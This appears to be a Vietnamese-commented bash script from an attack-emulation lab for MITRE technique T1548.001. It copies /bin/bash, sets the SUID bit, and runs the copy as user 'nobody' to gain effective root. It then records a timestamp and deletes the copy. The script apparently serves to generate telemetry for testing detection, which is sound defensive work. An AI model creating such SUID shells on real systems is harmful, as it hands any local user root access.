#!/usr/bin/env bash
# T1548.001 - tạo bản sao bash có bit SUID rồi dùng nó để lấy euid 0 từ tài khoản nobody
. "$(dirname "$0")/common.sh"; require_lab
step T1548.001 "chmod 4755 $LAB_DIR/zt-suidsh; chạy với tài khoản nobody"
t0=$(now)
cp /bin/bash "$LAB_DIR/zt-suidsh"
chmod 4755 "$LAB_DIR/zt-suidsh"
runuser -u nobody -- "$LAB_DIR/zt-suidsh" -p -c 'id' >/dev/null
gt T1548.001 suid "$t0" "$(now)"
rm -f "$LAB_DIR/zt-suidsh"
